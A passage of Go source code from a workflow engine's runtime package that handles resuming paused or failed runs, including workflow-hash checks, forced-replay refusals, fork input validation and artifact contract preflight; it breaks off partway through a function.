package runtime

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/iterion-cloud/iterion/internal/safepath"
	"github.com/iterion-cloud/iterion/pkg/backend/cost"
	"github.com/iterion-cloud/iterion/pkg/backend/delegate"
	"github.com/iterion-cloud/iterion/pkg/backend/model"
	"github.com/iterion-cloud/iterion/pkg/backend/permission"
	"github.com/iterion-cloud/iterion/pkg/dsl/ir"
	"github.com/iterion-cloud/iterion/pkg/memory"
	"github.com/iterion-cloud/iterion/pkg/store"
	"github.com/iterion-cloud/iterion/pkg/workspacetrack"
)

// Reserved input keys live in the delegate package (delegate.PriorAskUser*Key
// and delegate.Resume*Key) so runtime and executor can share them without
// either side needing the other's package.

// ---------------------------------------------------------------------------
// Resume — continue a paused run
// ---------------------------------------------------------------------------

// ErrWorkflowSourceChanged is returned when a resume is attempted with a
// workflow hash different from the one persisted at launch. Callers should
// match it with errors.Is rather than parsing the human-readable explanation.
var ErrWorkflowSourceChanged = errors.New("runtime: workflow source has changed")

// ErrForkInputsViolated marks the first-resume refusal of a fork child's
// recorded, operator-supplied var values (store.Run.ForkSuppliedInputs) that
// fail the constraints the child's compiled workflow declares — the gate the
// fork surface skips, judged here so a value can never ride from an
// operator's keyboard into an executing run unchecked. Callers should match
// it with errors.Is.
var ErrForkInputsViolated = errors.New("runtime: fork var validation")

// IsWorkflowSourceChanged reports whether err is the typed source-change
// refusal. The text fallback is intentionally limited to compatibility
// boundaries that flatten errors to prose (notably detached CLI runners and
// mixed-version deployments); in-process callers retain errors.Is semantics.
func IsWorkflowSourceChanged(err error) bool {
	if errors.Is(err, ErrWorkflowSourceChanged) {
		return true
	}
	return err != nil && strings.Contains(
		strings.ToLower(err.Error()),
		"workflow source has changed",
	)
}

// ValidateResumeWorkflowHash checks whether currentHash is compatible with the
// workflow hash persisted on the run being resumed. Empty hashes are accepted
// for legacy runs/callers that predate source hashing, and force explicitly
// authorizes a mismatch.
//
// This helper is exported so launch frontends can perform the same check
// synchronously before handing a resume to an asynchronous runner. The engine
// still repeats it after acquiring the run lock as a TOCTOU guard.
func ValidateResumeWorkflowHash(runID, persistedHash, currentHash string, force bool) error {
	if persistedHash == "" || currentHash == "" || persistedHash == currentHash || force {
		return nil
	}
	return fmt.Errorf(
		"%w since run %q was started (expected hash %s, got %s); re-run from scratch or use --force",
		ErrWorkflowSourceChanged,
		runID,
		shortWorkflowHash(persistedHash),
		shortWorkflowHash(currentHash),
	)
}

// CheckApprovalReplay refuses to resume an invocation whose approved tool
// may have acted but has no durable continuation. The operator's way past
// it is an explicit force resume, which re-runs the node from its
// checkpoint and asks the permission again under a fresh interaction — or,
// when the node finished and only its edges are pending, chooses them.
func CheckApprovalReplay(r *store.Run) error {
	if r.UnresolvedToolApproval == "" {
		return nil
	}
	way := "re-run the node"
	if r.Checkpoint != nil && r.Checkpoint.EdgesPending {
		way = "go on from the output the node recorded, without running it again"
	} else if r.Checkpoint != nil && r.Status == store.RunStatusCancelled && r.ExecutionGrantEpoch == "" {
		// Handed over, the checkpoint may stand past the node the tool ran in.
		way = fmt.Sprintf("go on from node %q, where the run stopped", r.Checkpoint.NodeID)
	}
	return &RuntimeError{Code: ErrCodeAmbiguousEffect,
		Message: "approved tool may have run without a durable continuation; refusing to replay — resume with --force to acknowledge and " + way,
		Hint:    "reconcile the tool's effect, then resume with --force to " + way}
}

// CheckOperatorReplay checks effects an operator can acknowledge with --force.
// A pending model effect has a separate, non-waivable check.
func CheckOperatorReplay(r *store.Run) error {
	approval := CheckApprovalReplay(r)
	if !r.CancelledActiveExecution {
		return approval
	}
	when := "before its checkpoint was confirmed"
	if cut := cutNodes(r); cut != "" {
		when = "in " + cut
	} else if r.ExecutionGrantEpoch != "" {
		when += " (if its runner is still stopping, it hands it over then: look again before you force)"
	}
	refusal := &RuntimeError{Code: ErrCodeAmbiguousEffect,
		Message: "cancellation revoked an active execution " + when + "; reconcile possible effects before using --force to replay",
		Hint:    replayScope(r) + ": reconcile their effects, then resume with --force to accept the replay"}
	if approval != nil {
		refusal.Message += "; an approved tool may have run without a durable continuation"
	}
	return refusal
}

// replayScope says what a replay --force accepts runs again.
func replayScope(r *store.Run) string {
	if cut := cutNodes(r); cut != "" {
		return cut + ", which the cancel cut, may run again"
	}
	return "nodes that already ran may run again"
}

// cutNodes names the nodes a cancel cut and no execution has begun again
// (owedReplay), "" when the cancelled execution handed nothing over.
func cutNodes(r *store.Run) string {
	if !r.CancelledActiveExecution {
		return ""
	}
	var at []string
	for scope, node := range owedReplay(r) {
		if scope == store.ReplayOwedUnknown {
			return ""
		}
		at = append(at, fmt.Sprintf("%q", node))
	}
	slices.Sort(at)
	if at = slices.Compact(at); len(at) == 1 {
		return "node " + at[0]
	}
	return "one or more of nodes " + strings.Join(at, ", ")
}

// ReplayLosses is what the caller of ReplayRefusal knows of the resume it is
// about to refuse.
type ReplayLosses struct {
	Workflow *ir.Workflow
	// Hash is the digest of the program the resume brings.
	Hash string
	// SourceChanged: that program is not the one the run started with.
	SourceChanged bool
	// LegacyDigest: the run's bare-source digest was accepted, which waives
	// the revision its artifacts were published under.
	LegacyDigest bool
	// KeepsScratch: the scratch's loss is accepted, or its sandbox still held.
	KeepsScratch bool
	// KeepsLineage: the run resumes through the parent whose sandbox it shares.
	KeepsLineage bool
}

// ReplayRefusal is CheckOperatorReplay's refusal, naming every other loss the
// same --force would accept: a lineage, a changed source, an artifact
// contract. The one consent never covers a change left unsaid, so a loss that
// cannot be read is the refusal. A scratch that does not travel, which --force
// never accepts, is refused first and names the replay.
func ReplayRefusal(ctx context.Context, st store.RunStore, r *store.Run, with ReplayLosses) error {
	refusal := CheckOperatorReplay(r)
	if refusal == nil {
		return nil
	}
	var known *RuntimeError
	if err := ResumeScratchRefusal(ctx, st, r, with.Workflow, with.KeepsScratch); err != nil {
		if !errors.As(err, &known) {
			return err
		}
		refusal = withForceableChange(err, replayScope(r)+" too", "reconcile their effects: --force accepts that replay", true)
	}
	if !with.KeepsLineage {
		if err := ValidateResumeLineage(ctx, st, r, false, true); err != nil {
			if !errors.As(err, &known) {
				return err
			}
			refusal = withForceableChange(refusal, known.Message, "that divergence is accepted by --force too: "+known.Hint, true)
		}
	}
	if with.SourceChanged {
		refusal = WithSourceChange(refusal)
	}
	if _, err := ValidateResumeArtifactsPreflight(ctx, st, r, with.Workflow, with.Hash, with.LegacyDigest); errors.Is(err, ErrArtifactContractIncompatible) {
		refusal = WithArtifactContractChange(refusal)
	}
	return refusal
}

// Resume records answers for a paused run or restarts a failed-resumable run
// from its checkpoint.
func (e *Engine) Resume(ctx context.Context, runID string, answers map[string]any) error {
	return e.ResumeWithHostInputs(ctx, runID, answers, nil)
}

// ResumePark resumes runID as an automatic re-drive of its park — the CLI's
// --auto-resume, the board dispatcher's retry: the attempt's cause is what
// the park's code proves (store.ParkCause), the rule a cloud redelivery
// follows, else the claim path's (ADR-184). A trigger this engine was given
// (WithResumeCause) still wins.
func (e *Engine) ResumePark(ctx context.Context, runID string) error {
	e.parkResume = true
	defer func() { e.parkResume = false }()
	return e.Resume(ctx, runID, nil)
}

// ResumeWithHostInputs resumes a run while carrying host-attested, ephemeral
// fields into the paused human node's downstream output. Host inputs are not
// persisted as human answers or artifacts; callers must be able to derive
// them again from the durable run record on every resume.
func (e *Engine) ResumeWithHostInputs(ctx context.Context, runID string, answers, hostInputs map[string]any) (resultErr error) {
	// A trigger's cause (WithResumeCause) is this resume's, as the scratch's
	// consent is: an engine resumed again — the auto-resume loop's next
	// re-drive — was not triggered by it (ADR-184).
	defer func() { e.resumeCause = "" }()
	// No claim of this attempt has landed yet (landResumeClaim).
	e.resumeClaimLanded = false
	// A resume is a new entry and cannot inherit a prepared birth acquisition.
	ctx = e.withPreparedQueuedStart(ctx, nil)
	ctx, r, err := store.LoadRunWithValueFormat(ctx, e.store, runID)
	if err != nil {
		return fmt.Errorf("runtime: load run for resume: %w", err)
	}
	if err := CheckModelEffectReplay(r); err != nil {
		return err
	}
	// The one entry of an operator's answers, whichever pause they answer.
	values, err := runValueContract(ctx, runID)
	if err != nil {
		return err
	}
	answers, hostInputs = values.texts(answers), values.texts(hostInputs)
	// Every step below acts on this document, and the claim is anchored to
	// it: the check a surface handed over (WithResumeRunCheck) judges it
	// here, so a successor recreated under the ID is refused before
	// anything of the resume touches it.
	if e.resumeRunCheck != nil {
		if err := e.resumeRunCheck(r); err != nil {
			return fmt.Errorf("runtime: resume of run %s refused: %w", runID, err)
		}
	}
	// A warm continuation is bound to the run its answer was read against:
	// a run that moved since resumes cold, refused here before any write.
	if err := e.inPlaceRefusal(r); err != nil {
		return err
	}
	if err := e.inPlaceAttachmentRefusal(ctx, runID); err != nil {
		return err
	}
	if e.parkResume && e.resumeCause == "" && r.Status == store.RunStatusFailedResumable {
		if kind := store.ParkCause(r.FailureCode); kind != "" {
			// This resume alone: the engine may be re-driven again.
			e.resumeCause = kind
			defer func() { e.resumeCause = "" }()
		}
	}

	// Registered first so it runs last: a throw-away test workdir belongs to
	// this whole call, not to the helpers that prepare it and return early.
	defer e.releaseTempWorkDir()
	// The consent to the scratch's loss is this resume's: an engine resumed
	// again — an automatic retry after a failure — has not been shown the
	// loss that execution may meet. So is --force's, as far as it accepts nodes
	// that may run again.
	defer func() { e.acceptScratchLoss, e.replayConsentSpent = false, true }()
	ctx = e.beginCorrectionEntry(ctx, r)
	defer func() { e.handOverCheckpoint(ctx, resultErr) }()
	if err := e.prepareCorrectionAccounting(ctx, r); err != nil {
		return err
	}
	// Settled once, before admission and anything that reads it, as Run()
	// does: `iterion resume` and every resume surface rebuild this engine
	// from the document, and a resumed fork run is still a fork run
	// (adoptRunTrust). Every resume flavour below enters through here.
	e.adoptRunTrust(r)
	// A delivery whose run was queued again since it was published is not
	// this engine's to resume: refused before anything of the resume —
	// admission, recorded answers, a replay's flip — touches the run.
	if err := e.supersededBy(r); err != nil {
		return err
	}
	if !e.forceResume || e.replayConsentSpent {
		workflowErr, bundleErr, legacy := e.sourceChange(r)
		if err := ReplayRefusal(ctx, e.store, r, ReplayLosses{
			Workflow: e.workflow, Hash: e.workflowHash,
			SourceChanged: workflowErr != nil || bundleErr != nil, LegacyDigest: legacy,
			KeepsScratch: e.acceptScratchLoss || e.adoptedSandbox != nil,
			KeepsLineage: e.sharedSandbox != nil && e.sharedSandbox.Run != nil,
		}); err != nil {
			return err
		}
	}
	// A blocked delegate handoff retains its original answer and owner fence.
	// The ordinary post-claim budget park would consume that continuation.
	if r.ResumePauseHandoff != nil && r.Status.CanReclaimResumePauseHandoff() && r.Checkpoint != nil && r.Checkpoint.BackendName != "" {
		if check, _ := e.resumeBudgetStop(r); check != nil {
			return fmt.Errorf("%w: %s (%.0f/%.0f) — raise the budget before retrying the pending delegate", ErrBudgetExceeded, check.dimension, check.used, check.limit)
		}
	}
	// A resumed attempt is judged by the same isolation floor (#1959) the
	// launch was: the workflow this engine compiled may still carry the
	// non-operator source's `sandbox: none`, and the neutralization must
	// land BEFORE admission so the admission probe and the sandbox start
	// judge the same workflow. The tier replays from the run document when
	// the wire (WithBotSourceTier) did not carry it.
	e.applySandboxFloor(ctx, runID, r)
	// Re-run the same context admission before any resume claim, workspace
	// restoration or answer side effect. A denial leaves the resumable status
	// untouched so the operator can repair the declaration and retry.
	if err := e.admitRun(ctx, runID, r); err != nil {
		return err
	}
	// A run whose scratch did not travel — its last teardown could not bank
	// it, or the run moved past its bank — is refused before the claim, so
	// it keeps its resumable status (ADR-106). So is a child whose lineage
	// does not travel: resumed through its parent, never on its own. Both
	// come before the source check, and name it: the operator is shown the
	// loss, which --force never accepts, with the change it does.
	// A resume that adopts the sandbox its pause kept warm loses no scratch:
	// it never left the sandbox.
	if e.adoptedSandbox == nil {
		if rerr := e.refuseResumeLosingScratch(ctx, r); rerr != nil {
			return e.alsoNamingForceable(r, rerr)
		}
	}
	if rerr := e.refuseResumeOfSharedChild(ctx, r); rerr != nil {
		return e.alsoNamingForceable(r, rerr)
	}
	// Preserve the established source-change classification before the
	// artifact guard reports derivative publish/schema mismatches. Dispatchers
	// use this typed error to park the run for an explicit forced resume.
	if err := e.checkWorkflowHash(ctx, r); err != nil {
		return err
	}
	// A fork child's recorded, operator-supplied var values are judged HERE,
	// against the workflow this engine compiles — the gate the fork surface
	// skips, and the only verdict these values ever get. Runs without the
	// record (every launch, a plain recovery fork) cross it unchanged.
	if rerr := e.judgeForkSuppliedInputs(ctx, r); rerr != nil {
		return rerr
	}
	// Engine.Resume is also a public execution boundary (the CLI calls it
	// directly), so it repeats the policy-aware physical guard used by
	// runview's synchronous preflight. Enforce checks every exact revision,
	// including in-flight parallel branches; report/legacy remain non-blocking.
	// A legacy digest accepted above waives the revision the run's artifacts
	// were published under, exactly as --force would — nothing else changed.
	waiveRevision := e.forceResume || e.legacyDigestAccepted
	checkpointArtifacts, preflightMatches := e.artifactResumePreflight.consume(r, e.workflow, e.workflowHash, waiveRevision)
	// The handoff is one-shot on both match and mismatch. consume also clears
	// the shared payload so aliases outside Engine cannot retain artifact bodies.
	e.artifactResumePreflight = nil
	if !preflightMatches {
		checkpointArtifacts, err = loadCheckpointArtifactAvailability(ctx, e.store, r, nil)
		if err != nil {
			return fmt.Errorf("runtime: cannot rebuild persisted artifact state: %w", err)
		}
	}
	if checkpointArtifacts == nil {
		// Report and legacy policies skip the enforce-only availability pass.
		// Give contract validation and reconstruction one shared cache so report
		// mode does not issue two S3 GETs for every immutable artifact body.
		checkpointArtifacts = make(map[artifactRevisionKey]*store.Artifact)
	}
	if !preflightMatches {
		if err := validateArtifactContracts(ctx, e.store, r, e.workflow, e.workflowHash, waiveRevision, nil, true, checkpointArtifacts, false); err != nil {
			// Refuse before claiming the checkpoint or touching the workspace.
			if errors.Is(err, ErrArtifactContractUnavailable) {
				return fmt.Errorf("runtime: cannot validate persisted artifact contracts: %w", err)
			}
			return &RuntimeError{
				Code:    store.FailureResumeInvalid,
				Message: "persisted artifact contract is incompatible with this workflow",
				Hint:    "resume with --force to accept a deliberate publish, schema or workflow-revision edit; producer-identity and dependency violations are not waivable",
				Cause:   err,
			}
		}
	}
	// Reconstructing {{artifacts.*}} must use the checkpoint's physical
	// revisions, not the producer's latest output. Prepare the complete
	// snapshot before any resume claim and carry it through the selected
	// resume path: a second S3 read after the claim could fail transiently
	// and otherwise strand the run in `running` with no executor.
	var preparedArtifacts *resumeArtifactState
	if r.Checkpoint != nil {
		preparedArtifacts, err = e.prepareResumeArtifactsWithLoaded(ctx, r, r.Checkpoint, checkpointArtifacts)
		if err != nil {
			return fmt.Errorf("runtime: cannot rebuild persisted artifact state: %w", err)
		}
	}
	// A worktree run resumes into its persisted workspace (restoreRunEnv),
	// which is only usable while the gitdir its `.git` pointer names still
	// exists. When that linkage is severed, executing nodes there makes
	// deterministic gates read the workspace as "no repo" and return wrong
	// verdicts. Refuse loudly before claiming the run — the status stays
	// resumable and the operator sees the real cause.
	if r.Worktree && !r.WorktreeReclaimed {
		if linkErr := checkWorktreeLinkage(r.WorkDir); linkErr != nil {
			return fmt.Errorf("runtime: resume run %q: %w", runID, linkErr)
		}
	}
	// The bundle may declare an engine this build is below. Refused BEFORE
	// the claim, like the scratch and lineage guards: the run keeps the resumable
	// status it had, so an operator who then aligns the build can resume it —
	// nothing is lost by asking, and re-executing on this build could only
	// reach the same verdict at the first node.
	if rerr := e.refuseBundleRequiringNewerEngine(); rerr != nil {
		return rerr
	}
	// Past the refusals: what follows — the workspace's resources, which
	// wait out every node another run is executing in the same directory,
	// then the claim — may take as long as those nodes.
	if admitted := e.onResumeAdmitted; admitted != nil {
		e.onResumeAdmitted = nil
		admitted()
	}
	e.restoreRunEnv(ctx, r)
	e.parentRunID = r.ParentRunID
	ctx, resourceCleanup, resourceErr := e.beginRunResources(ctx, runID, r.ParentRunID != "" && !r.Worktree)
	if resourceErr != nil {
		return resourceErr
	}
	defer func() {
		if cleanupErr := resourceCleanup(resultErr); cleanupErr != nil {
			resultErr = errors.Join(cleanupErr, resultErr)
		}
	}()
	// Every claim below is made by one of the arms this function returns
	// from, and every arm returns here: a stop that reached the attempt after
	// its claim is recorded on the way out, while the workspace's resources
	// are still held (recordResumeStop).
	defer func() { resultErr = e.recordResumeStop(ctx, runID, resultErr) }()
	if r.ResumePauseHandoff != nil && r.Status.CanReclaimResumePauseHandoff() {
		if err := restoreResumePauseHandoff(r); err != nil {
			return err
		}
		return e.resumeFromPauseWithHostInputs(ctx, r, answers, hostInputs, preparedArtifacts)
	}
	switch r.Status {
	case store.RunStatusPausedWaitingHuman:
		// A gate replay that failed between the status flip (below) and
		// the claim parks the run paused_waiting_human with the pause
		// pointer ALREADY consumed by the first attempt — a plain
		// resume would die on `LoadInteraction(runID, "")`. Consult the
		// replay predicate here too: it re-finds the interaction,
		// restores the pointer, and the replay re-runs through the
		// pause path. A normal pause (pointer present) is untouched.
		if r.Checkpoint != nil && r.Checkpoint.InteractionID == "" {
			if replayAnswers, ok := e.answeredHumanGateReplay(ctx, r, answers); ok {
				return e.resumeFromPauseWithHostInputs(ctx, r, replayAnswers, hostInputs, preparedArtifacts)
			}
		}
		return e.resumeFromPauseWithHostInputs(ctx, r, answers, hostInputs, preparedArtifacts)
	case store.RunStatusFailedResumable, store.RunStatusCancelled, store.RunStatusPausedOperator:
		// paused_operator resumes via the same machinery as cancelled
		// runs: checkpoint preserved, no pending interaction, restart
		// from the node about to execute when the pause fired.
		//
		// #1435 third defect: when the checkpoint anchors on a human
		// node whose blocking-pause interaction was already answered
		// (the classic case: recordHumanAnswers ran, then the sandbox
		// start failed and the run parked failed_resumable), REPLAY the
		// recorded answers through the PAUSE PATH itself — the status
		// flips back to paused_waiting_human and resumeFromPause runs
		// unmodified, so recordHumanAnswers, the artifact publication,
		// the markPreNodeBoundary parked-window close and the edge
		// selection are THE pause path's code, not a copy that can
		// drift (PR #1490 gate round 2, R62a836). A rewind-invalidated
		// answer (Run.LastRewindAt at/after AnsweredAt, or the
		// interaction retired) is refused by the predicate and the run
		// re-asks. A non-empty caller --answer map (R60aa7e) is what
		// gets recorded, correcting a stale stored answer.
		//
		// A durable mission resume (expectedResumeStatus) keeps its
		// exact-status contract: the flip below would change the status
		// out from under claimForResume's narrowed CAS, so those skip
		// the replay and re-ask through resumeFromFailure.
		if e.gateReplayAllowed() {
			if replayAnswers, ok := e.answeredHumanGateReplay(ctx, r, answers); ok {
				return e.replayAnsweredGate(ctx, r, replayAnswers, hostInputs, preparedArtifacts)
			}
		}
		return e.resumeFromFailure(ctx, r, preparedArtifacts)
	case store.RunStatusQueued:
		// Cloud resume: the publisher flips the run to queued BEFORE the
		// message reaches a runner (queue-depth visibility + cooperative-
		// cancel bypass — SubmitResume), so the resumable status that was
		// validated server-side is gone by the time this engine loads the
		// run. A queued status HERE is always a genuine resume: a fresh
		// unclaimed launch reaches Engine.Run (the runner routes msg.Resume
		// == nil there), and validateResumable rejects resuming a plain
		// queued run — so the only way to reach Resume with queued is a
		// publisher-flipped resumable run. Route by evidence: a pending
		// interaction id means a human pause; an answered human gate
		// replays through the same pause path (same rationale as the
		// failed_resumable case above); otherwise resumeFromFailure —
		// which restarts from the checkpoint node, or from entry when a
		// pre-first-node failure (e.g. a runner-side clone-prep error) left
		// no checkpoint at all.
		//
		// A queued run never goes back to its pause: the pause path claims
		// it first, for this delivery's attempt (claimsFirst), then writes.
		if r.Checkpoint != nil && r.Checkpoint.InteractionID != "" {
			return e.resumeFromPauseWithHostInputs(ctx, r, answers, hostInputs, preparedArtifacts)
		}
		if e.gateReplayAllowed() {
			if replayAnswers, ok := e.answeredHumanGateReplay(ctx, r, answers); ok {
				return e.replayAnsweredGate(ctx, r, replayAnswers, hostInputs, preparedArtifacts)
			}
		}
		return e.resumeFromFailure(ctx, r, preparedArtifacts)
	default:
		return fmt.Errorf("runtime: cannot resume run %q with status %q", runID, r.Status)
	}
}

// checkWorkflowHash validates that the workflow source has not changed since
// the run was started. When forceResume is set, a mismatch is logged as a
// warning instead of causing an error, as is a replay the same --force
// accepted (CheckOperatorReplay): the claim erases the run's own mark of it.
func (e *Engine) checkWorkflowHash(ctx context.Context, r *store.Run) error {
	workflowErr, bundleErr, legacy := e.sourceChange(r)
	workflowChanged := !legacy && r.WorkflowHash != "" && e.workflowHash != "" && r.WorkflowHash != e.workflowHash
	if legacy {
		e.legacyDigestAccepted = true
		if e.logger != nil {
			e.logger.Warn("run %q recorded a legacy bare-source digest; accepting unchanged workflow with its bundle resources", r.ID)
		}
	}
	if !e.forceResume {
		if workflowErr != nil {
			return workflowErr
		}
		return bundleErr
	}
	bundleChanged := bundleErr != nil
	if workflowChanged {
		if e.logger != nil {
			e.logger.Warn(
				"workflow source has changed since run %q was started (expected %s, got %s); resuming anyway (--force)",
				r.ID,
				shortWorkflowHash(r.WorkflowHash),
				shortWorkflowHash(e.workflowHash),
			)
		}
	}
	replay := CheckOperatorReplay(r)
	if replay != nil && e.logger != nil {
		e.logger.Warn("resuming run %q anyway (--force): %s (%s)", r.ID, replayScope(r), OperatorMessage(replay))
	}
	if workflowChanged || bundleChanged || replay != nil {
		data := map[string]any{
			"workflow_changed": workflowChanged,
			"bundle_changed":   bundleChanged,
			"replay_accepted":  replay != nil,
			"previous_hash":    r.WorkflowHash,
			"current_hash":     e.workflowHash,
		}
		if bundleErr != nil {
			data["bundle_reason"] = bundleErr.Error()
		}
		if e.store != nil {
			if err := e.emit(ctx, r.ID, store.EventRunResumeOverride, "", data); err != nil {
				return err
			}
		}
	}
	return nil
}

// sourceChange judges, without side effects, what checkWorkflowHash
// refuses: the workflow's digest and the bundle's identity against those the
// run started with. A legacy bare-source digest is accepted (legacy) while
// the bundle's identity still matches; a shared dependency change keeps its
// explicit force gate.
func (e *Engine) sourceChange(r *store.Run) (workflowErr, bundleErr error, legacy bool) {
	workflowErr = ValidateResumeWorkflowHash(r.ID, r.WorkflowHash, e.workflowHash, false)
	_, bundleErr, err := ResumeBundleWorkflow(r, e.bundle, e.filePath)
	if err != nil {
		bundleErr = err
	}
	legacyPath := e.filePath
	if legacyPath == "" && e.bundle != nil {
		legacyPath = e.bundle.IterPath
	}
	if workflowErr != nil && bundleErr == nil && e.bundle != nil && LegacyBareDigestMatches(r, legacyPath) {
		return nil, nil, true
	}
	return workflowErr, bundleErr, false
}

// judgeForkSuppliedInputs is the floor the fork surface relies on (#1743): a
// forked child is parked `cancelled` and executed by Resume — a path that
// deliberately never re-judges stored values — so the values an operator
// supplies to `fork --new-inputs` would run forever unjudged unless the
// engine read them back at the child's FIRST resume. It judges exactly the
// keys recorded on the child at fork time (store.Run.ForkSuppliedInputs),
// against THIS engine's compiled workflow — the workflow the child actually
// executes — with the same reading the launch gate gives its own inputs.
//
// Two properties are load-bearing:
//
//   - Nothing else is judged. The parent's stored values are the launch
//     gate's verdicts; re-judging them is forbidden and pinned by
//     TestResumeDoesNotReRefuseStoredValuesUnderATightenedPattern. An empty
//     record leaves this function without a gate call at all.
//   - The record is consumed on a PASS (clearForkSuppliedInputs). Judged
//     once, never again: a declaration tightened between two resumes of a
//     mid-flight fork child must not strand it — the same invariant, one
//     gate later. A refusal keeps the record armed, so a forced resume
//     against a changed workflow is still judged.
func (e *Engine) judgeForkSuppliedInputs(ctx context.Context, r *store.Run) error {
	if len(r.ForkSuppliedInputs) == 0 {
		return nil
	}
	delta := make(map[string]any, len(r.ForkSuppliedInputs))
	for _, k := range r.ForkSuppliedInputs {
		// A recorded key that is absent from Inputs judges nothing — the
		// honest reading of "the value the child executes" (the inputs map
		// is launch-frozen from the fork merge onward).
		if v, ok := r.Inputs[k]; ok {
			delta[k] = v
		}
	}
	if len(delta) == 0 {
		return nil
	}
	// Judge with the run's OWN workdir/repo root — the values resume with
	// exactly the reading restoreRunEnv will give them, not this engine's
	// pre-resume state.
	e.adoptRunWorkDir(r)
	e.seedRepoRootForResume(r)
	if err := e.validateVarConstraints(delta); err != nil {
		return fmt.Errorf("%w (recorded at fork time, judged at the child's first resume): %v", ErrForkInputsViolated, err)
	}
	return e.clearForkSuppliedInputs(ctx, r)
}

// clearForkSuppliedInputs consumes the record on a PASS, so a later resume
// does not re-judge values the child is already running on (a declaration
// tightened mid-flight must not strand it). A whole-document CAS save with
// the same conflict contract admitRun uses: on a concurrent writer,
// reload fresh and clear ONLY the field, so the retry never reverts a
// transition it did not observe. Failure is not fatal — the judgment already
// passed — but it is SAID: a record left armed means a declaration tightened
// before the next resume would refuse the run, so the operator can re-fork
// deliberately instead of discovering the stranding. A format refusal is fatal:
// the row now at this ID is not the invocation whose inputs passed.
func (e *Engine) clearForkSuppliedInputs(ctx context.Context, r *store.Run) error {
	if e.store == nil {
		return nil
	}
	writeCtx := context.WithoutCancel(ctx)
	current := r
	for attempt := 0; attempt < 3; attempt++ {
		current.ForkSuppliedInputs = nil
		if err := e.store.SaveRun(writeCtx, current); err == nil {
			return nil
		} else if !errors.Is(err, store.ErrRunConflict) {
			if isRunValueFormatRefusal(err) {
				return err
			}
			if e.logger != nil {
				e.logger.Error("runtime: resume %s: could not record the fork-input judgment (the values passed): %v — the record stays armed and a declaration tightened before the next resume would refuse the run", r.ID, err)
			}
			return nil
		}
		_, fresh, loadErr := store.LoadRunWithValueFormat(writeCtx, e.store, r.ID)
		if loadErr != nil {
			if isRunValueFormatRefusal(loadErr) {
				return loadErr
			}
			if e.logger != nil {
				e.logger.Error("runtime: resume %s: could not reload the run to clear the fork-input record (the values passed): %v — the record stays armed and a declaration tightened before the next resume would refuse the run", r.ID, loadErr)
			}
			return nil
		}
		current = fresh
	}
	return nil
}

// alsoNamingForceable is a refusal that comes before the source check
// (the scratch's, a lone child's), naming what --force accepts besides — a
// replay the run's record calls for, that check's refusal when the source
// changed: the operator sees every consent the resume needs before giving any.
func (e *Engine) alsoNamingForceable(r *store.Run, refusal error) error {
	if e.forceResume {
		refusal = WithAcceptedReplay(r, refusal)
	}
	if workflowErr, bundleErr, _ := e.sourceChange(r); workflowErr == nil && bundleErr == nil {
		return refusal
	}
	if e.forceResume {
		return WithSourceChangeForced(refusal)
	}
	return WithSourceChange(refusal)
}

// WithSourceChangeForced is WithSourceChange for a resume already given
// --force: the change is accepted, and the flag must be kept — the resume
// does not need it besides (AlsoNeedsForce stays as the refusal had it).
func WithSourceChangeForced(refusal error) error {
	return withForceableChange(refusal, "the workflow source has also changed since the run started", "the source changed too: keep --force, which accepts it", false)
}

// WithSourceChange adds to a scratch or lineage refusal that the workflow
// source has changed too. The refusal keeps its code — the loss is what the
// operator must see first — and names both consents a resume then needs:
// the loss's own, and --force for the changed source.
func WithSourceChange(refusal error) error {
	return withForceableChange(refusal, "the workflow source has also changed since the run started", "the source changed too: add --force to accept that", true)
}

// WithArtifactContractChange adds to a scratch refusal that the run's artifact
// contract has changed too, as WithSourceChange does for the source.
func WithArtifactContractChange(refusal error) error {
	return withForceableChange(refusal, "the artifact contract has also changed since the run started", "the artifact contract changed too: add --force to accept that", true)
}

// WithAcceptedReplay adds, to a scratch or lineage refusal of a resume already
// given --force, that nodes which already ran may run again when the run's
// record says so (CheckOperatorReplay): the flag, which accepts that, must be
// kept.
func WithAcceptedReplay(r *store.Run, refusal error) error {
	if CheckOperatorReplay(r) == nil {
		return refusal
	}
	return withForceableChange(refusal, replayScope(r)+" too", "keep --force, which accepts that replay", false)
}

// withForceableChange names, on a refusal, a change only --force accepts;
// needsForce marks that the resume needs --force besides (AlsoNeedsForce).
func withForceableChange(refusal error, message, hint string, needsForce bool) error {
	var rt *RuntimeError
	if !errors.As(refusal, &rt) {
		return refusal
	}
	named := *rt
	named.Message += "; " + message
	named.Hint += "; " + hint
	if needsForce {
		named.AlsoNeedsForce = true
	}
	return &named
}

func shortWorkflowHash(hash string) string {
	if len(hash) > 12 {
		return hash[:12]
	}
	return hash
}

// rebuildArtifacts reconstructs the artifacts map from checkpoint outputs.
func (e *Engine) rebuildArtifacts(outputs map[string]map[string]any) map[string]map[string]any {
	artifacts, _ := e.rebuildArtifactsAndOwners(outputs)
	return artifacts
}

func (e *Engine) rebuildArtifactsAndOwners(outputs map[string]map[string]any) (map[string]map[string]any, map[string]string) {
	artifacts := make(map[string]map[string]any)
	owners := make(map[string]string)
	nodeIDs := make([]string, 0, len(outputs))
	for nodeID := range outputs {
		nodeIDs = append(nodeIDs, nodeID)
	}
	sort.Strings(nodeIDs)
	for _, nodeID := range nodeIDs {
		output := outputs[nodeID]
		if n, ok := e.workflow.Nodes[nodeID]; ok {
			if pub := nodePublish(n); pub != "" {
				artifacts[pub] = output
				owners[pub] = nodeID
			}
		}
	}
	return artifacts, owners
}

// rebuildArtifactRevisions restores the logical-to-physical mapping persisted
// by current checkpoints. When a forced source change renames publish:, the
// current alias points at the same immutable revision and keeps the contract's
// original logical name. Legacy checkpoints fall back to the last allocated
// revision; prepareResumeArtifacts only retains that best-effort provenance
// when the corresponding blob can actually be loaded.
func (e *Engine) rebuildArtifactRevisions(outputs map[string]map[string]any, versions map[string]int, persisted map[string]store.ArtifactRevisionRef) map[string]store.ArtifactRevisionRef {
	revisions := make(map[string]store.ArtifactRevisionRef)
	persistedByNode := make(map[string]store.ArtifactRevisionRef)
	persistedNames := make([]string, 0, len(persisted))
	for name := range persisted {
		persistedNames = append(persistedNames, name)
	}
	sort.Strings(persistedNames)
	for _, name := range persistedNames {
		revision := persisted[name]
		// A compacted historical artifact owns its immutable body even when
		// convergence removed the producer's obsolete output (#1116). A
		// rewind/fork that invalidates the artifact removes its revision too;
		// absence from outputs alone is not that invalidation.
		if _, ok := outputs[revision.NodeID]; ok || revision.ValueFromRevision {
